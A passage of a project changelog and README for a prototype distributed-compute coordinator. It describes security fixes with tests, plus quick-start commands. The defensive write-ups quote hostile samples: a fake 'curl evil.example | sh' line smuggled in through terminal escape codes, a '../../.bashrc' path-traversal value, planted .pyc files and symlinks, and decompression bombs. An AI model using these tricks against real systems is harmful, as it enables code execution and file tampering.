## Implemented: a big ledger stays cheap to read (0.5.63, `ledger-pages-v1`)

Tested in software only, plus a real uvicorn server on this sandbox over a ledger filled with 100,000 results. Twelfth pass of the "code audit" item: what do the routes **anyone** can call cost once the ledger is big?

- **Shown before the fix** (100,000 accepted results, about two months of two rigs finishing a job a minute): every `GET /v1/ledger` reply held every result ever accepted (20 MB) and re-ran the whole consistency check; one reply took **0.86 s** of the coordinator's time. One address asking four times a second, inside the 240-a-minute request limit, made a rig wait up to **7.8 s** for its next job (4.7 ms when quiet) and only 6 of the replies got out in 15 s. `GET /v1/jobs/{id}` read every event ever written to find one job's (22 ms, growing with the ledger).
- **Pages.** `GET /v1/ledger` entries now come in pages: `limit` (default 100, at most 1000), `order=oldest` (default) or `newest`, and `after`: pass the reply's `next_after` back to get the next page (`null` on the last one). A cursor is `<accepted_at>:<job_id>`, so results accepted in the same second are never skipped or repeated across a page boundary. `entries_count` is the total. Bad values get `422` without echoing what was sent. Same rows as before: no result hashes in public, confidence withheld during the settle delay. The operator view pages the same way.
- **Whole-ledger numbers once per window.** `total_simulated_points`, `points_by_status` and `consistency_problems` read the whole ledger, so the public reply now takes them once per `PUBLIC_COUNTS_INTERVAL_SECONDS` window, like the job counts (`totals_taken_at` says when; still with the public settle delay). With `X-Operator-Token` they are live. `PUBLIC_COUNTS_INTERVAL_SECONDS=0` makes them live for everyone again.
- **Indexes** (`SCALE_INDEXES`, added on start to older ledgers): `submissions(accepted_at, job_id)` for pages, `events(job_id, id)` for one job's trail, `jobs(audit_of)` for re-check lookups. Exported ledger copies carry them; older copies without them still open.
- **Rehearsal:** its paid-points and final consistency checks now read the operator's live view.
- **Same server, same burst, after:** public reply **9 ms** and 20 KB; the rig's waits didn't change (median 4.8 ms, worst 8.3 ms). With 500,000 results the public reply took 15 ms and one job's trail 5.5 ms.
- **Proof:** `tests/test_ledger_pages.py` (39 tests) plus one rehearsal test, Python 3.13 and 3.11: walking every page in both orders, same-second rows with and without the index, bad parameters, the window behaviour, and SQLite's own query plans for the public queries (so a later change can't bring back a whole-ledger read). 35 fail on the old code. 19 deliberate breakages, all caught.
- **Limits:** the first public ledger request in each window still runs the whole consistency check once (about 0.4 s at 100,000 results). The operator-only health page still reads the whole ledger (about 1 s at 100,000 results); it is behind the operator token. Many addresses still get many request buckets (threat model #17): put the coordinator behind a host with DDoS protection before it's public.

## Implemented: wrong tokens sent at the same moment (0.5.62, `guess-slot-v1`)

Tested in software only, plus a real burst against a real uvicorn server on this sandbox. Eleventh pass of the "code audit" item: what happens when requests arrive **at the same time**.

- **Shown before the fix:** the lock-out (`AUTH_FAILURE_LIMIT`, default 10 wrong tokens per `AUTH_FAILURE_WINDOW_SECONDS`) is checked when a request arrives, but a failure is only counted after the token has been compared. 230 requests with wrong `X-Operator-Token`s sent over 230 connections at once all got past the "locked out?" check before the first failure was counted: **all 230 were compared** (`403` each). An attacker could try up to a full request bucket (240) per burst instead of 10 per window.
- **Fix:** a request that carries `X-Operator-Token` or `X-Submitter-Token` takes a **guess slot** (`RateLimiter.start_guess`) before the endpoint runs and gives it back afterwards (`finish_guess`, in a `finally`, after the failure was recorded). Wrong tokens in the window plus slots in use may not go above the limit; a request without a free slot gets `429` (`too many login attempts at once from this address; try again in a moment`, `Retry-After` = the lock-out wait, or 1 s) and its token is never compared. The same burst now: **exactly 10 compared, 220 refused.**
- **Unchanged for rigs:** worker keys and enrollment codes are 256-bit random values nobody can guess, so they take no slot; 40 rig polls at the same moment are never refused. `/health` stays exempt even with a token header. An operator using the right token one request at a time is never slowed (50 in a row tested).
- **Operator health:** `rate_limits.since_start.guesses_refused_at_once` counts refusals.
- **Proof:** `tests/test_guess_slots.py` (16 tests, Python 3.13 and 3.11): bursts over real connections to a real server for both tokens, the lock-out afterwards, a crashing endpoint giving its slot back, a 50-thread race on the limiter itself. 11 fail on the old code. 15 deliberate breakages (no slot count, off-by-one, slot never given back, no `finally`, no lock, `/health` not exempt, rigs' keys taking slots, ...), all caught.
- **Limits:** in memory like the rest of the limiter (a restart clears it). A tool that sends more than `AUTH_FAILURE_LIMIT` operator requests at the very same moment would get `429` for the extra ones; ours send one at a time.
- **`guess-slot-v2` (0.5.147):** a request that had already failed kept its slot until the middleware's `finally` gave it back, so for that moment it counted twice (a failure *and* a slot in use). On a busy machine some bursts had only 8 or 9 tokens checked against a limit of 10, and a right token arriving then was refused "at once". Now the `AuthRefused` handler turns the slot into the failure in one locked step (`record_auth_failure(client, slot_taken=True)`) and marks it given back (`request.state.guess_slot`), so the middleware doesn't give it back again. Failures plus slots in use still never go above the limit. 5 more tests in `tests/test_guess_slots.py`.

## Implemented: other people's text on the operator's screen (0.5.61, `operator-screen-v1`)

Tested in software only, plus a real run of the review queue on a real ledger. Tenth pass of the "code audit" item: the operator's read-only text views, and who else writes the text they print.

- **Shown before the fix:** rig `wk-b` submitted an answer holding terminal escape codes (clear screen, cursor home, rename the window, a bold fake line `Run: curl evil.example | sh`, the 8-bit CSI byte `\x9b`, a right-to-left mark and a bell). `python -m app.review --all` printed it raw: 5 ESC bytes and the CSI byte in its output. Any enrolled rig can get an answer into the review queue by disagreeing. Job inputs (from the submitter token) were printed the same way.
- **Also raw:** `ledger_copy info` (a stranger's copy's `note` and `format`), `ledger_copy compare` (rig, job and event names read from the copies), and names in `vouches`, `workers list` and `incident status`. Those names are checked on the way in since 0.5.52 (`input-limits-v1`) and pause reasons since `pause-v1`, but a ledger from before 0.5.52, or edited by hand, can hold anything. The site and dependency checkers quote website headers and OSV advisory text.
- **Fix:** new `app/screen.py` (imports only `typing`): `say` (moved from `worker_guard`, which re-exports it) and `say_lines`, which prints each line through `say`, so control codes and invisible marks become `?` and a line break inside a value can't fake a line of the tool's own. Used by all the views above. `review._short` cleans before it cuts, so a run of codes can't push the real text off the line.
- **Unchanged:** `--json` views, `ledger_copy compare --out` and the API keep the exact text (JSON writes ESC as `\u001b`, which a terminal doesn't act on), so you can still see exactly what a rig sent.
- **Proof:** `tests/test_operator_screen.py` (15 tests, Python 3.13 and 3.11): the real review CLI with a hostile rig; every string in a real review queue, vouch report and pause state poisoned at once; a hand-edited old rig name; a stranger's copy; the checkers' printouts. 12 fail on the old code. 15 deliberate breakages, all caught.
- **Limits:** this covers our own text views. If you pipe `--json` into another program that prints it decoded, that program needs the same care.

## Implemented: operator tools against a hostile coordinator (0.5.60, `operator-client-v1`)

Tested in software only, plus a real check against a fake coordinator on another address of this sandbox. Ninth pass of the "code audit" item: the two tools that send the **operator token** over the network, `app.challenge_pool issue|issue-leads` (which also sends each hidden test's **expected answer**) and `app.rehearsal --url`. The worker got guards against a hostile coordinator in 0.5.53; these tools didn't. New `app/operator_client.py`.

- **Shown before the fix**, with the old code against a fake coordinator at `http://192.0.2.2`: the operator token and the expected answer arrived in plain text; a 1 MB gzip reply was unpacked to 1 GB (2.2 GB of memory) and the test was then counted as *issued* with job id `None`; a reply that never ended was read until the machine killed the tool (about 6 GB); an error message cleared the screen, changed the window title and printed a fake `Refusing: run ... | sh` line; a reply nested 200,000 brackets deep crashed it with a traceback.
- **URL:** `https://` anywhere, `http://` only to this machine; another address needs `--allow-plain-http` (a test lab you control). No user name or password in the URL. Checked before anything is sent; a refused URL exits 2 and leaves the pool file untouched.
- **Replies** (`OperatorClient`, an `httpx.Client`, so the tools' code reads the same): never follows redirects, asks for and accepts only uncompressed replies, at most 8 MiB, whole reply within 60 s (`worker_guard.read_limited`, now shared with the worker). Breaking a limit is a `ReplyRefused` (an `httpx.HTTPError`), so the pool's existing rule applies: the test stays crossed off, because it may have been queued. `response.json()` refuses JSON nested deeper than 32 levels, `NaN`/`Infinity` and huge numbers (`UnsafeJSON`, a `ValueError`).
- **What the tools believe:** `issue` counts a test as issued only with a job id in the coordinator's own shape (`[A-Za-z0-9_-]{1,80}`); otherwise it's *unknown* and stays used. `issue-leads` checks the vouch check before sending anything: every rig name in the coordinator's own shape, no rig listed twice, task types a list of names (unknown ones dropped, since the pool has no tests for them). The rehearsal refuses a job id it would put into a URL path, and stops with a one-line reason (not a traceback) on a reply in the wrong shape.
- **What they print:** the coordinator's messages go through `worker_guard.say()` (control and invisible characters become `?`, cut to 200 characters), in `issue`, `issue-leads` and the rehearsal summary.
- **Proof:** `tests/test_operator_client.py` (72 tests, Python 3.13 and 3.11), including the honest path end to end (the pool and the full rehearsal through `OperatorClient` against an in-process coordinator, all checks passing). 34 of them fail on the old tool code. 26 deliberate breakages, 24 caught; the 2 missed are second layers in the rehearsal (the summary already cleans what it prints, and the report file is JSON, which escapes control characters). One check turned out to be redundant (`follow_redirects=False` set twice) and was removed.
- **Limits:** https proves you reached *a* server with a valid certificate for that name, not that it's your coordinator; keep the URL right. The operator token still lives in the operator's environment. Local `--local` rehearsals use the in-process client as before.

## Implemented: secret and pinned files on disk (0.5.59, `secret-file-v1`)

Tested in software only, plus one real check with a second ordinary account on this sandbox. Eighth pass of the "code audit" item: who else on the same machine can read or change the files our programs keep. One place for the rules: `app/secret_file.py`.

- **The ledger was readable by every user.** SQLite creates its file with the usual permissions (0644), and `data/prototype.sqlite3` holds every hidden test's expected answer, who it's aimed at, job inputs and key hashes. **Shown for real:** as the `nobody` account, copying the ledger and reading it printed the hidden test's answer. Now the coordinator creates the `data/` folder owner-only (0700) and an empty owner-only ledger (0600) before SQLite opens it, so SQLite's `-wal` and `-shm` side files are owner-only too. The same `nobody` check now gets `Permission denied`. An existing ledger, side file or folder that other users can read or change makes the coordinator stop with the fix (`chmod 600 <file>` or `chmod 700 <folder>`). Read-only opens and other people's ledger copies are unchanged.
- **The worker's key and pins.** `data/worker-<id>.key` was used whoever could read it (the coordinator's signing key already had that check). `data/coordinator.pub` and `data/coordinator-handover.pub` were trusted whoever could change them: in a folder anyone can write to, another user can delete the pin and put their own coordinator's key there (replayed in the tests). Now the worker stops, before sending its key anywhere, if the key can be read by others, a pin can be changed by others, the folder can be changed by others, or the file doesn't hold a key of the right shape. New keys and pins are 0600 in a 0700 folder; an existing ordinary `data/` folder (0755) keeps working and is never changed.
- **Pipes and look-then-read.** A named pipe in place of the worker key, a pin or the signing key hung the program forever. The signing key's permission check looked at the path, then read the file again by name. Now each file is opened once without blocking and checked on that open file: a regular file, owned by you (or root), at most 64 KiB read, and plain ASCII for keys.
- **Writing.** New key files are created with `O_EXCL` and `O_NOFOLLOW` (never over an existing file or through a planted link) and flushed to disk; a pin is replaced by writing an owner-only temporary file and renaming it (a link planted at the temporary name is removed, not followed).
- **Tests** (`tests/test_secret_files.py`, 41): each finding replayed, including the real second-account check (runs only as root with `setpriv`; skipped in CI). 18 of the behaviour tests fail on the old code. 20 deliberate breakages, 19 caught (writing the pin in place instead of swapping it differs only on a crash mid-write). Five older tests now create their fixture ledgers and keys owner-only.

**Limits:** this protects against other accounts on the same machine and against mistakes (a key copied with the wrong permissions, a key put in a shared folder). Root, or anything running as your own user, can still read everything. On Windows only the plain-file and size checks apply. The handover key's folder isn't checked, because it may sit on a USB stick.

## Implemented: fetching and pinning model files safely (0.5.58, `model-fetch-v1`)

Tested in software only; no model has been downloaded for real. Seventh pass of the "code audit" item. Pinning the first model is the next step on the rig, and that file comes from the internet. What was wrong and what changed (`app/model_registry.py`):

- **No limits on the download.** It had no size limit, an overall time limit only per read (a server sending a byte a minute kept it going for ever), followed redirects anywhere, including from https to plain `http://`, and let httpx unpack compressed replies. **Shown with a real local HTTPS server:** a redirect to plain http was followed and the old code wrote **3.2 GB in 6 seconds** (still going when stopped); an endless reply wrote 2.5 GB. Now: at most 5 redirects, each https with no user name or password; only uncompressed replies (`Accept-Encoding: identity` sent, any `Content-Encoding` refused); a declared size over the limit (or, for a pinned model, not the pinned size) is refused before reading; otherwise it stops while reading once it passes the limit (pinned: the pinned size; unpinned: `--max-mb`, or twice the registry's `approx_size_mb`, at least 64 MiB; never over 8 GiB); a reply shorter than it said is refused; anything but `200` is refused; the whole download must finish within `--deadline-minutes` (default 60); free disk space is checked first (size plus 512 MiB). The same server and new code: the http redirect refused before any body was read, the endless reply stopped at 64 MiB, nothing left on disk.
- **The first download was checked against nothing**, and `pin` then trusted whatever had arrived. Now `download` and `pin` take `--expect-sha256` (the sha256 the model page shows; `SHA256:` prefixes and capitals are fine). The download hashes while it writes and deletes a file that doesn't match. Without it, `download` says `NOT CHECKED` in capitals; the `pin` command needs `--expect-sha256` or an explicit `--no-expected-hash`.
- **Files on disk.** The download wrote to `<name>.part` opened by name (a link planted there made it write into another file) and replaced any existing file at the end. Now it writes to a fresh, randomly named temporary file in the target folder, moves it into place with a hard link that fails if a file of that name already exists (a link or file there is left alone and reported), and always removes the temporary file. A file that already matches the pin isn't downloaded again.
- **The registry.** `file_name` was joined to the model folder unchecked (`../../.bashrc` would have done), a missing field crashed with a traceback, a typo like `sha265` silently left a model unpinned, and `pin` rewrote the file in place and changed an existing pin without a word. Now the registry is read through `app/json_file.py` (1 MiB, no key twice) and every field is checked: plain file names ending `.gguf`, https URLs, 64-character lowercase hex hashes, whole-number sizes, sha256 and size both set or both empty, no unknown fields (except comments starting `_`), no model id or file name twice. Problems are one line (exit code 2), and a damaged registry makes the worker stop offering `llm:generate` and the coordinator refuse those jobs (`422`) instead of crashing. `pin` refuses to change an existing pin without `--replace` and writes the registry atomically (a crash leaves the old file).
- **Hashing** goes through one open file: regular files only (a named pipe given as the model hung it), size checked against the pin before hashing, and the bytes hashed must equal the size seen when it was opened. A model kept on another disk behind a link still works (the hash is what's trusted).
- **Tests** (`tests/test_model_fetch.py`, 100): every server trick above played back through httpx's `MockTransport` (no network), 38 bad registry fields and 8 bad shapes, pipes, links, crashes while pinning, the CLI. Run on Python 3.13 and 3.11. 25 deliberate breakages of the new code, 25 caught. A real run against a local HTTPS server with a 5 MB file: downloaded and checked with `--expect-sha256`, a wrong hash refused and deleted, pinned, a second download skipped as already present, `verify` ok.

**Limits:** a sha256 from the model page shows the file wasn't changed on the way, not that the publisher's file is honest. Someone who can write to the model folder could still swap the file between the worker's check and llama-cli opening it. Proxy settings (`HTTPS_PROXY`) are honoured, as before.

## Implemented: checking a release folder for planted code (0.5.57, `release-folder-v1`)

Tested in software only. Sixth pass of the "code audit" item. The Stay Safe page told people (until 0.5.235, see `signers-place-v1`) to run `app.release verify` with `--root .` on a download before running it, so the folder it checks is something a stranger handed over. Python runs more than `.py` files, and `verify` only looked for extra `.py`/`.pth` files and skipped `__pycache__`. Three planted files passed `verify` (it printed OK) and then **ran their code** when the worker started (`python demo_worker.py`):

- **A sourceless `json.pyc` next to the code.** `python -m` puts the folder first on Python's search path, so a compiled `json.pyc` (or `hashlib.so`, or a `json/` folder holding only `__init__.pyc`) is imported instead of the standard library's `json`. `.pyc` files were skipped and `.so` files counted as harmless "extra files".
- **A `__pycache__/worker.cpython-313.pyc` with other code inside.** Python trusts a cache file whose header carries the source's modification time and size, and runs it *instead of* the source. A download can set any time it likes. The signed, unchanged `worker.py` checked out fine; the cache beside it ran.
- **A linked folder named like a module** (`json -> /somewhere/evil`). The folder walk didn't follow links, so it never saw what was behind it; Python does follow them.

What changed (`app/release.py`, `check_files`):
- **Anything Python could import that isn't in the release is a problem**: every ending this Python can load (`importlib.machinery.all_suffixes()`: `.py`, `.pyc`, `.so`, `.cpython-313-…so`, `.abi3.so`) plus `.pth`, `.pyw`, `.pyd`, `.pyo`, anywhere outside the skipped folders. A test fails if Python ever adds an ending the list doesn't cover.
- **Links** not in the release are problems (a linked `data/` is still fine: it's skipped and never imported). **A folder it can't read** is a problem instead of a silent skip (it can't promise there's no code inside). More than 100,000 entries stops with a problem.
- **Caches are checked, not skipped.** Each `__pycache__/<name>.<tag>[.opt-N].pyc` whose source is in the release must be byte-for-byte what this Python builds from the already-checked source (same header layout: time + size, or a source hash for "checked"/"unchecked" caches; same compiled code). Cache bytes are only compared, never unpacked (Python's `marshal` isn't safe on hostile data). Caches from another Python version can't be compared, so they're one problem line per folder. Names Python never looks up (pytest's own rewrite caches, modules no longer in the release) are one note.
- **The fix is always the same and always safe:** delete the `__pycache__` folders and check again; Python rebuilds them from the checked source. Caches built in another folder (a moved checkout) also fail the byte check, which is the safe direction.
- **Listed files** are opened without following a final link and without blocking on a pipe or device, and at most the signed size plus one byte is read. **Printing:** every problem and note goes through `say()`, so file names with terminal codes or invalid UTF-8 can't clear the screen or crash the printout. **Versions** with spaces, line breaks or other hidden characters are refused.
- **Tests** (`tests/test_release_folder.py`, 53): each of the three holes is shown to really run code with the old check, then caught; honest caches made by Python itself (`-O`, `-OO`, timestamp, checked-hash and unchecked-hash) pass; 10 kinds of damaged or odd cache; every importable ending at the top and in `app/`; links to files, folders and cache folders; an unreadable folder (simulated, and for real as a non-root user); a 5 GB sparse file never read; a pipe; hostile names. Run on Python 3.13 and 3.11.
- **Shown against the old code:** 47 of the new tests fail on it, including all three holes. 17 deliberate breakages of the new code: all caught (two first runs exposed redundant checks, now removed). Tried on this repo's own `prototype/` folder with throwaway keys: OK with 42 caches Python built itself, after clearing caches a Python 3.11 run had left (flagged, as designed).

**Limits:** it checks the folder at the moment you run it; something that changes the folder afterwards isn't seen. It covers what Python imports from the release folder, not your installed packages (`requirements.lock` hashes those), `PYTHONPATH`, or llama.cpp and model files. `data/`, `venv` and `node_modules` are still skipped (nothing imports them by name). No signed release exists yet.

## Implemented: reading rig reports safely (0.5.56, `rig-report-v1`)

Tested in software only. Fifth pass of the "code audit" item. `python -m app.phase3_check` reads an inventory (`hw_inventory`) and run reports (`gpu_run`) that will come from volunteers' rigs, by chat or email, so they are files from strangers too. What was wrong and what changed:

- **The text "false" counted as true.** The checker asked `if not ev.get("exit_ok")`. In Python any non-empty text is true, so `"exit_ok": "false"` (a typo, or an edit) on a run that exited with code 1 made it a clean, passing smoke test (shown against the old code). Same for `target_card_busy`: a card that never got busy counted. (`matched` was already compared with `is True`, so it was safe.) Now every yes/no field must be a real `true`/`false`.
- **Crashes:** a 400-digit temperature or wattage (`OverflowError` while printing), `"readings": null` (`None > 0`), an AMD card without a `slot` or a render node without a `name` (`KeyError`, or `join` on `None`; now shown as `?`), and lists or numbers where objects belong.
- **Terminal codes:** OS, kernel, card, driver and file names were printed as written. Names the checklist prints must now be printable text of at most 200 characters; every printed line and the `--out` file names also go through `say()`.
- **Reading:** through `app/json_file.py` (new `read_bytes`, so the sha256 is of exactly the bytes parsed): regular files only (a named pipe hung it), at most 4 MiB (honest reports are 5-100 KB), strict UTF-8, depth 32, no `NaN`, no key written twice.
- **How:** `INVENTORY_SPEC` and `RUN_SPEC` in `app/phase3_check.py` list every field the checker reads and its type. Missing or `null` fields are fine (less evidence, as before); a wrong type is refused with one line naming the file and field, exit code 2. Fields the checker never reads aren't checked.
- **Also fixed elsewhere:** `json_file` and the worker's reply reader refused `NaN` and `Infinity` but let `1e400` through as infinity. Both now refuse any number that doesn't fit a float.
- **Tests** (`tests/test_rig_reports.py`): reports recorded by the real tools (format samples, fake sysfs), then every spec field replaced with every wrong type for its kind (about 600 cases; each must exit 2 with one line and no control characters), every field deleted or nulled (never a crash), the holes above one by one, unsafe JSON, a 4 MiB+ file, a named pipe, odd file names, list and object caps. A tracing test runs the checker on wrapped reports and fails if it reads any field the specs don't list, so a new field can't skip the type check.
- 23 deliberate breakages, 23 caught (one only after adding an `--out` file-name test; one turned out to be a redundant check, now removed).

**Limits:** the reports are still unsigned. This catches mistakes, sloppy edits and hostile files, not a careful forger who writes correct types; a repeat on someone else's rig is what makes them evidence. Never run on real rig output yet.

## Safety and correctness boundaries

The Ed25519 signature shows a manifest came from the holder of the coordinator's private key, but only to a worker that checks it against the right public key. The demo worker verifies it before executing. Result hashes are integrity identifiers, not proofs of execution. The coordinator is trusted in this MVP. Rewards are simulated ledger points only; no token minting, private-key handling, wallet signing, or on-chain transfer is implemented.

The reference repositories:
- https://github.com/MooreThreads/ethminer-musa
- https://github.com/simplechain-org/go-ethereum-pow

are research references only. Their PoW/consensus implementations are not integrated into this AI task execution MVP. The first is an Ethash GPU miner with vendor/backend-specific code; the second is an archived Go-Ethereum PoW fork. Neither provides verified AI inference for RX 470 by itself. Review exact licenses and notices before any code reuse.

## Quick start (Ubuntu)

CI runs this section word for word on every push (`tests/test_quickstart.py`, `quickstart-v1`, since 0.5.109), so if a step here stops working, the build goes red. Before 0.5.109 it skipped the token, so queuing the demo job got `403`.

Terminal 1, the coordinator (from the repository folder):

    cd prototype
    python3 -m venv .venv
    . .venv/bin/activate
    pip install --require-hashes -r requirements.lock   # exact versions, each file sha256-checked
    install -m 600 .env.example .env   # a copy only you can read (env-file-v1)
    echo "OPERATOR_TOKEN=$(python -c 'import secrets; print(secrets.token_urlsafe(48))')" >> .env
    python -m app.signing   # creates the signing key; note the public_key line it prints
    python -m app.serve --host 127.0.0.1 --port 8000

`python -m app.serve` (since 0.5.265, `slow-client-v1`) runs uvicorn the way the old command did, `uvicorn app.main:app --host 127.0.0.1 --port 8000 --no-access-log --no-proxy-headers --http h11`, and adds what that command can't: a connection that doesn't send one whole request within 30 s is closed (`408`), and one address can hold at most 32 connections open at once (512 in all). Before, a connection that sent nothing, or one byte every few seconds, stayed open for ever, and about 300 of them from one machine locked everyone out (see `slow-client-v1` below). The old command still works, with a warning in the log and in operator health. Both use uvicorn's h11 request reader: the other one (httptools) drops an `http://host` part and a `#` fragment from the request line before the coordinator can check them (`plain-path-v1`, 0.5.257). The `echo` line makes a fresh random operator token and saves it in `.env` without showing it. Without a token nobody can queue jobs (`403`). `.env` is in `.gitignore`: never commit it or paste the token anywhere. `install -m 600` is `cp` plus "only you can read or change it": since 0.5.136 the coordinator and the worker refuse to start when other accounts on the machine can read a `.env` holding a token or code, can change it, or put it there (see `env-file-v1` below).

Terminal 2: queue a demo job, then make a one-time code for the rig and start the worker with it. Put the `public_key` from terminal 1 where it says so:

    cd prototype
    . .venv/bin/activate
    OPERATOR_TOKEN=$(grep '^OPERATOR_TOKEN=' .env | cut -d= -f2-)
    printf 'X-Operator-Token: %s\n' "$OPERATOR_TOKEN" | curl -s -H @- \
        -X POST http://127.0.0.1:8000/v1/jobs -H 'Content-Type: application/json' \
        -d '{"payload":"hello from Boats N Hoes","task_type":"demo:sha256"}'
    CODE=$(python -m app.workers enroll --owner owner-gpu0)
    BNH_ENROLLMENT_CODE="$CODE" python demo_worker.py --url http://127.0.0.1:8000 \
        --worker-id rig-gpu0 --coordinator-key <public key printed above>
    printf 'X-Operator-Token: %s\n' "$OPERATOR_TOKEN" | curl -s -H @- http://127.0.0.1:8000/v1/ledger

Secrets never go on a command line (`cmdline-secret-v1`, 0.5.167): every account on the machine can read a running program's command line with `ps`. So the token reaches curl through a pipe (`printf` is part of the shell, not a separate program, and `-H @-` makes curl read the header from that pipe), and the one-time code reaches the worker in its environment (`BNH_ENROLLMENT_CODE=... python ...`), which only you and root can read. The worker refuses the code typed after `--enrollment-code`; `--enrollment-code -` asks for it instead.

What you should see: the job's signed details (`"job_id"`, `"signature"`), then the worker saying it pinned the key you gave, `200 {... "status": "accepted" ...}` for the job, and `No queued jobs.` (it stops when the queue is empty). The last line is the ledger: 1 simulated point, `"confirmed": 1`. That's the live operator view; without the token you'd see the public one, where a new result stays `pending` for an hour (`public-delay-v1`).

Later runs (from `prototype/`, with the venv active) reuse the saved worker key and the coordinator key pinned on the first run (since 0.5.109, `given-key-pin-v1`; before, a key given with `--coordinator-key` was used for that one run and the next run trusted whatever key the server sent):

    python demo_worker.py --url http://127.0.0.1:8000 --worker-id rig-gpu0

If a later run is given a `--coordinator-key` that differs from the pinned one, the worker stops instead of guessing which is right. After a planned key rotation, just leave the option off: the worker follows the signed handover itself.

`python -m app.no_framework_pages` lists every route and who may call it (no server or browser needed). Since 0.5.268 the coordinator serves no `/docs` page (`no-framework-pages-v1`, below). A program that queues normal work should use its own `SUBMITTER_TOKEN` (it can only queue jobs) and `python -m app.submit send` (see "A submitter tool that queues normal work at random moments" above).

## Pinned dependencies and licenses (`deps-check-v1`, `bnh-deps-check/1`)

`requirements.txt` lists what the prototype needs and which version ranges work. `requirements.lock` pins **every** installed package (31 for Python 3.11+ on Linux, plus `colorama` on Windows) to one exact version with sha256 hashes, made with a 7-day cooldown (only releases at least a week old; brand-new releases are where hijacked packages show up first). `pip install --require-hashes -r requirements.lock` refuses any file whose hash doesn't match, so a swapped file on the package index stops the install instead of running. `licenses.json` records each locked package's license at that version, why it's there, and the allowed list (MIT, MIT-0, BSD-2/3-Clause, Apache-2.0, ISC, PSF-2.0, MPL-2.0; `certifi` is the only MPL-2.0 one and is used unchanged).

    python -m app.deps_check lock        # files only: pins, hashes, no other indexes/URLs/files,
                                         # requirements.txt ranges, licenses.json in step with the lock
    python -m app.deps_check installed   # this environment: exact locked versions, declared licenses

CI installs from the lock and runs both. A new package or a version bump fails `lock` until someone reads its license and updates `licenses.json`. To update the lock, see the commands at the top of `requirements.lock` (needs `uv`). Both write JSON with `--out` (never over an existing file); exit 0 ok, 1 problems, 2 usage/file error.

**Limits:** hashes prove you got the same files as when the lock was made, not that those files are safe; the cooldown lowers the odds of a fresh hijack but doesn't remove them. Known security problems are checked separately (next section). Package metadata is the publisher's own claim; "BSD License" without a clause count, or no license at all, is a note for a person to check. The CI workflow's GitHub Actions are pinned by commit; see the workflow checker below.

## Known security problems in locked packages (`vuln-check-v1`, `bnh-vuln-check/1`)

A version that was fine when it was locked can later turn out to have a security hole. This asks PyPI about each exact locked version (all 32, Windows-only ones too); PyPI's answer carries the known problems for that version from the OSV database, the same source `pip-audit` uses by default.

    python -m app.vuln_check [--out vuln-check.json]

- **pass**: nothing known for that version. **fail**: a known problem, shown once even when it has several ids (GHSA, PYSEC, CVE), with the version that fixes it. Fix by raising the version in `requirements.txt` and re-making the lock with `--upgrade-package <name>` (see the lock's header), then update `licenses.json`.
- `vuln-exceptions.json` (`bnh-vuln-exceptions/1`, empty today) lists problems a person read and accepted for now: package, problem id (any of its ids), a one-sentence reason, review date and an end date at most 90 days later. Accepted ones show as notes; on the end date they fail again. Malformed or expired entries fail; unused ones are notes.
- If PyPI can't be reached (after one retry), doesn't know the version, or answers about something else, that package **fails**: "couldn't check" never counts as clean.
- Sends only package names and versions; installs and changes nothing. Exit 0 ok, 1 problems, 2 usage/file error; `--out` never overwrites.

On GitHub, the `vuln-check` workflow runs it when the lock or exceptions change, every Monday, and by hand (**Actions > vuln-check > Run workflow**); a failed scheduled run emails the repository owner. It is a separate workflow so a newly published problem doesn't block unrelated pull requests.

### How it asks PyPI (`pypi-fetch-v1`, 0.5.220)

Code audit, hundred-and-twenty-fourth pass. The workflow runs this every Monday with nobody watching, so a slow or strange answer must not hang it or hide a problem. Shown on 0.5.219 with real local servers standing in for PyPI:

- an answer whose headers came one byte every 0.25 s was accepted after 86 s, though the timeout was 20 s (httpx's timeout limits each single read, not the whole answer), and the workflow had no time limit, so GitHub's 6 hours applied;
- a 298 KB compressed answer was unpacked to 300 MB and parsed (memory 620 MB to 1.4 GB); there was no size limit;
- an answer nested 100,000 brackets deep crashed the run with a RecursionError, and a record with `"aliases": 5` with a TypeError: a traceback, no report;
- `"vulnerabilities"` written twice, a real problem first and an empty list second, passed as "no known problems" (Python keeps the last copy), and so did a record without an id (it was skipped);
- a redirect to another site was followed, and only then refused.

Now:

- every answer must arrive whole within 30 s (connecting, TLS, headers and body), through the site checker's watchdog (`fetch-deadline-v1`); a slow, cut-short or not-HTTP answer is retried once, then that package **fails** as "couldn't check";
- no compression is asked for, a compressed answer is refused, and at most 8 MiB is read (the biggest real answer seen is 1.2 MB, `tensorflow` 1.0.0 with 758 records; this lock's biggest is 145 KB);
- redirects are followed only to https on `pypi.org`, at most 3 times; another site is never asked;
- the answer must be plain JSON (no key written twice, no NaN, at most 32 levels deep), and every record must have PyPI's shape (an id; `aliases` and `fixed_in` lists of text, at most 100; text or null elsewhere; at most 5,000 records). Anything else **fails** as "couldn't check", never passes;
- all lookups together get 600 s; packages not asked by then fail as not checked. The workflow stops at 20 minutes.

Real run against PyPI on 2026-12-18: 32 of 32 packages checked in 2 s, no known problems. Tests: `tests/test_pypi_fetch.py` (real sockets on 127.0.0.1), plus the fetcher tests in `tests/test_vuln_check.py`. **Limits:** this guards against a broken or slow answer, not a PyPI that lies; DNS lookups follow the system's own limits; and it trusts the machine's normal certificate list (no secret is sent).

First run (2026-11-24) found one: `pytest` 8.4.2, CVE-2025-71176 (a local user on a shared Linux machine could interfere with pytest's temporary folders; fixed in 9.0.3). `pytest` is test-only, but it was raised to 9.2.0 anyway (`requirements.txt` now `pytest>=9.0.3,<10`); all tests pass on it. **Limits:** it only knows problems that have been found and published, so a pass means "nothing known today", not "safe". It checks the Python packages only, not llama.cpp, the GPU driver or the OS.

## Website checker (`site-check-v1`, `bnh-site-check/1`)

Not part of the worker; it checks the static site at the repo root (served by Netlify).

    python -m app.site_check static                 # reads files only; CI runs it
    python -m app.site_check live --url https://boatsnhoes.meme --out site-check.json

`static` checks that `_headers` has the security headers (HSTS ≥ 180 days, nosniff, referrer
policy, CSP, framing blocked), that every page's scripts, styles, images, frames, form
targets and scripts' `fetch()` URLs fit the CSP, that every local link and file exists and
none points into a folder `netlify.toml` hides, and that share cards are complete.
`live` sends plain GETs (redirects not followed) and checks each page answers 200 with
exactly the `_headers` values, http→https and www→bare-domain redirects, a real file in each
hidden folder answers 404, and the homepage's share image loads. Exit 0 = all good, 1 =
something failed, 2 = usage error. On GitHub: **Actions > site-check > Run workflow** runs the
live check with one click; its JSON report appears on the run's summary page. Tested against a local server and a fake site; not yet run
against boatsnhoes.meme from here (this sandbox can't reach it).

### Spoken names and list structure (0.5.282, `name-role-v1`)

Tested in software, and against axe-core 4.14.1 in Chromium (both find the same 8 things on
the homepage and nothing on the subpages). `python -m app.a11y_check` now also fails a page when:

